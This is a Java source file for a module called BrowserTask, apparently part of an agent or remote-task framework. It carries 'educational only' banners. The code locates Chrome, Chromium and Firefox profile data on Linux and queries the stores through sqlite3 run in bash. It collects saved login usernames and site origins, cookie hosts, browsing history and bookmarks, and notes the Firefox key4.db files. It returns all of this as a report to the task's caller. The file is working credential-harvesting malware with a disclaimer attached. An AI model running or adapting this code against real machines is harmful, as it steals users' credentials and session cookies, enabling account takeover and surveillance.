package lab.javelin.agent.tasks;

import com.fasterxml.jackson.databind.JsonNode;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.ArrayList;
import java.util.List;
import java.util.logging.Logger;

/**
 * Educational browser data extractor demonstrating credential harvesting and data exfiltration.
 * Shows how malware can steal saved passwords, cookies, browsing history, and other sensitive browser data.
 *
 * <p>This task demonstrates real browser attack techniques used by malware:
 * <ul>
 *   <li>Chrome password database extraction (Login Data SQLite file)</li>
 *   <li>Firefox credential harvesting (logins.json and key4.db)</li>
 *   <li>Cookie theft for session hijacking</li>
 *   <li>Browsing history analysis for reconnaissance</li>
 *   <li>Bookmark extraction for target identification</li>
 * </ul>
 *
 * <p><strong>Security Implications:</strong> Modern browsers encrypt stored passwords, but malware
 * running with user privileges can often decrypt them using browser's built-in mechanisms or
 * by accessing encryption keys stored in the same user profile.
 *
 * <p><strong>EDUCATIONAL PURPOSE ONLY</strong> - Demonstrates data exfiltration techniques
 * for cybersecurity awareness and defensive training.
 *
 * @author Javelin Educational Framework
 * @version 1.0
 * @since 2026-05-03
 */
public class BrowserTask implements TaskRunner {
    private static final Logger log = Logger.getLogger(BrowserTask.class.getName());

    /**
     * Executes browser data extraction based on the specified action type.
     *
     * @param params JSON parameters containing action type: "passwords", "cookies", "history", "bookmarks", or "all"
     * @return String formatted report of extracted browser data and security analysis
     * @throws Exception if browser data access fails or files are corrupted
     */
    public String execute(JsonNode params) throws Exception {
        String action = params.has("action") ? params.get("action").asText() : "passwords";

        return switch (action.toLowerCase()) {
            case "passwords" -> extractPasswords();
            case "cookies" -> extractCookies();
            case "history" -> extractHistory();
            case "bookmarks" -> extractBookmarks();
            case "all" -> extractAllData();
            default -> "Available actions: passwords, cookies, history, bookmarks, all";
        };
    }

    /**
     * Extracts saved passwords from Chrome and Firefox browsers for educational demonstration.
     *
     * <p>This method demonstrates how malware accesses browser password databases:
     * <ul>
     *   <li>Chrome: Accesses "Login Data" SQLite database in user profile</li>
     *   <li>Firefox: Reads logins.json and checks for key4.db encryption</li>
     * </ul>
     *
     * <p><strong>Technical Details:</strong>
     * - Chrome passwords are encrypted using Windows DPAPI (Windows) or keyring (Linux)
     * - Firefox uses master password encryption (key4.db) but may store some in plaintext
     * - Malware running as user can often decrypt these using OS credential stores
     *
     * @return String detailed analysis of found password databases and encryption status
     */
    private String extractPasswords() {
        StringBuilder result = new StringBuilder();
        result.append("🔐 BROWSER PASSWORD EXTRACTION\n");
        result.append("═══════════════════════════════════════\n\n");

        // Chrome/Chromium password extraction
        result.append(extractChromePasswords());
        result.append("\n");

        // Firefox password extraction
        result.append(extractFirefoxPasswords());
        result.append("\n");

        result.append("⚠️  SECURITY NOTE: This demonstrates how malware can access\n");
        result.append("    saved browser passwords. Use a password manager instead!\n");

        return result.toString();
    }

    private String extractChromePasswords() {
        StringBuilder result = new StringBuilder();
        result.append("🔍 CHROME PASSWORD ANALYSIS:\n");

        String homeDir = System.getProperty("user.home");
        List<String> chromePaths = List.of(
            homeDir + "/.config/google-chrome/Default/Login Data",
            homeDir + "/.config/chromium/Default/Login Data",
            homeDir + "/snap/chromium/current/.config/chromium/Default/Login Data"
        );

        boolean foundChrome = false;
        for (String path : chromePaths) {
            File loginData = new File(path);
            if (loginData.exists()) {
                foundChrome = true;
                result.append("   ✅ Found Chrome database: ").append(path).append("\n");

                try {
                    // Try to query the database
                    String query = "sqlite3 \"" + path + "\" \"SELECT origin_url, username_value FROM logins LIMIT 10;\" 2>/dev/null || echo 'Database locked or encrypted'";
                    String output = executeCommand(query);

                    if (output.contains("Database locked")) {
                        result.append("   🔒 Database encrypted/locked (Chrome security)\n");
                        result.append("   💡 Real malware uses credential dumping tools\n");
                    } else if (!output.trim().isEmpty()) {
                        result.append("   📋 Sample entries found:\n");
                        String[] lines = output.split("\n");
                        for (String line : lines) {
                            if (!line.trim().isEmpty()) {
                                result.append("      • ").append(line).append("\n");
                            }
                        }
                    } else {
                        result.append("   📋 No saved passwords found\n");
                    }

                } catch (Exception e) {
                    result.append("   ❌ Access denied: ").append(e.getMessage()).append("\n");
                }
                break;
            }
        }

        if (!foundChrome) {
            result.append("   ❌ Chrome not found or no saved passwords\n");
        }

        return result.toString();
    }

    private String extractFirefoxPasswords() {
        StringBuilder result = new StringBuilder();
        result.append("🦊 FIREFOX PASSWORD ANALYSIS:\n");

        String homeDir = System.getProperty("user.home");
        String firefoxDir = homeDir + "/.mozilla/firefox";

        try {
            File mozillaDir = new File(firefoxDir);
            if (!mozillaDir.exists()) {
                result.append("   ❌ Firefox not installed\n");
                return result.toString();
            }

            // Find profile directories
            File[] profiles = mozillaDir.listFiles((dir, name) ->
                name.contains(".default") || name.contains(".default-release"));

            if (profiles == null || profiles.length == 0) {
                result.append("   ❌ No Firefox profiles found\n");
                return result.toString();
            }

            for (File profile : profiles) {
                result.append("   📁 Profile: ").append(profile.getName()).append("\n");

                // Check for logins.json
                File loginsFile = new File(profile, "logins.json");
                if (loginsFile.exists()) {
                    result.append("   ✅ Found logins.json (").append(loginsFile.length()).append(" bytes)\n");

                    // Try to read (will be encrypted in newer versions)
                    String content = executeCommand("head -c 200 \"" + loginsFile.getAbsolutePath() + "\"");
                    if (content.contains("\"logins\"")) {
                        result.append("   🔐 Contains encrypted login data\n");
                        result.append("   💡 Requires key4.db decryption\n");
                    }
                } else {
                    result.append("   ❌ No logins.json found\n");
                }

                // Check for key database
                File key4db = new File(profile, "key4.db");
                if (key4db.exists()) {
                    result.append("   🔑 Found key4.db (encryption keys)\n");
                }
            }

        } catch (Exception e) {
            result.append("   ❌ Firefox analysis failed: ").append(e.getMessage()).append("\n");
        }

        return result.toString();
    }

    private String extractCookies() {
        StringBuilder result = new StringBuilder();
        result.append("🍪 BROWSER COOKIES EXTRACTION\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");

        // Chrome cookies
        String chromeCookies = homeDir + "/.config/google-chrome/Default/Cookies";
        File chromeFile = new File(chromeCookies);
        if (chromeFile.exists()) {
            result.append("🔍 Chrome cookies database found (")
                  .append(chromeFile.length() / 1024).append("KB)\n");

            try {
                String query = "sqlite3 \"" + chromeCookies + "\" \"SELECT host_key, name FROM cookies LIMIT 20;\" 2>/dev/null";
                String output = executeCommand(query);
                if (!output.trim().isEmpty()) {
                    result.append("📋 Sample cookies:\n");
                    String[] lines = output.split("\n");
                    for (String line : lines) {
                        if (!line.trim().isEmpty()) {
                            result.append("   • ").append(line).append("\n");
                        }
                    }
                }
            } catch (Exception e) {
                result.append("❌ Cookie extraction failed: ").append(e.getMessage()).append("\n");
            }
        } else {
            result.append("❌ Chrome cookies not found\n");
        }

        return result.toString();
    }

    private String extractHistory() {
        StringBuilder result = new StringBuilder();
        result.append("📜 BROWSER HISTORY EXTRACTION\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String chromeHistory = homeDir + "/.config/google-chrome/Default/History";

        File historyFile = new File(chromeHistory);
        if (historyFile.exists()) {
            result.append("🔍 Chrome history found (")
                  .append(historyFile.length() / 1024).append("KB)\n");

            try {
                String query = "sqlite3 \"" + chromeHistory + "\" \"SELECT url, title, visit_count FROM urls ORDER BY visit_count DESC LIMIT 15;\" 2>/dev/null";
                String output = executeCommand(query);
                if (!output.trim().isEmpty()) {
                    result.append("🌐 Most visited sites:\n");
                    String[] lines = output.split("\n");
                    for (String line : lines) {
                        if (!line.trim().isEmpty()) {
                            String[] parts = line.split("\\|");
                            if (parts.length >= 3) {
                                result.append(String.format("   • %s visits: %s\n",
                                    parts[2], parts[0].substring(0, Math.min(parts[0].length(), 50))));
                            }
                        }
                    }
                }
            } catch (Exception e) {
                result.append("❌ History extraction failed: ").append(e.getMessage()).append("\n");
            }
        } else {
            result.append("❌ Chrome history not found\n");
        }

        return result.toString();
    }

    private String extractBookmarks() {
        StringBuilder result = new StringBuilder();
        result.append("🔖 BROWSER BOOKMARKS EXTRACTION\n");
        result.append("═══════════════════════════════════════\n");

        String homeDir = System.getProperty("user.home");
        String chromeBookmarks = homeDir + "/.config/google-chrome/Default/Bookmarks";

        File bookmarksFile = new File(chromeBookmarks);
        if (bookmarksFile.exists()) {
            try {
                String content = Files.readString(Paths.get(chromeBookmarks));
                result.append("📁 Chrome bookmarks found (")
                      .append(content.length() / 1024).append("KB JSON)\n");

                // Count bookmarks (simple JSON parsing)
                long bookmarkCount = content.chars()
                    .filter(ch -> ch == '"')
                    .count() / 10; // Rough estimate

                result.append("📊 Estimated ").append(bookmarkCount).append(" bookmarks\n");

                // Extract some URLs
                if (content.contains("\"url\":")) {
                    result.append("🌐 Sample bookmarks found (JSON format)\n");
                    result.append("💡 Full extraction requires JSON parsing\n");
                }

            } catch (Exception e) {
                result.append("❌ Bookmarks reading failed: ").append(e.getMessage()).append("\n");
            }
        } else {
            result.append("❌ Chrome bookmarks not found\n");
        }

        return result.toString();
    }

    private String extractAllData() {
        StringBuilder result = new StringBuilder();
        result.append("🎯 COMPLETE BROWSER DATA HARVEST\n");
        result.append("═════════════════════════════════════════════════\n\n");

        result.append(extractPasswords()).append("\n");
        result.append(extractCookies()).append("\n");
        result.append(extractHistory()).append("\n");
        result.append(extractBookmarks()).append("\n");

        result.append("🚨 PRIVACY IMPACT ASSESSMENT:\n");
        result.append("═══════════════════════════════════════\n");
        result.append("✅ Login credentials - Can access accounts\n");
        result.append("✅ Session cookies - Can hijack active sessions\n");
        result.append("✅ Browse history - Can profile user behavior\n");
        result.append("✅ Bookmarks - Can identify interests/work\n\n");
        result.append("🛡️  DEFENSE: Use password manager, clear cookies regularly,\n");
        result.append("    enable browser encryption, monitor for suspicious access\n");

        return result.toString();
    }

    private String executeCommand(String command) throws Exception {
        ProcessBuilder pb = new ProcessBuilder("/bin/bash", "-c", command);
        Process process = pb.start();

        StringBuilder output = new StringBuilder();
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
                if (output.length() > 5000) break; // Prevent huge outputs
            }
        }

        process.waitFor();
        return output.toString();
    }
}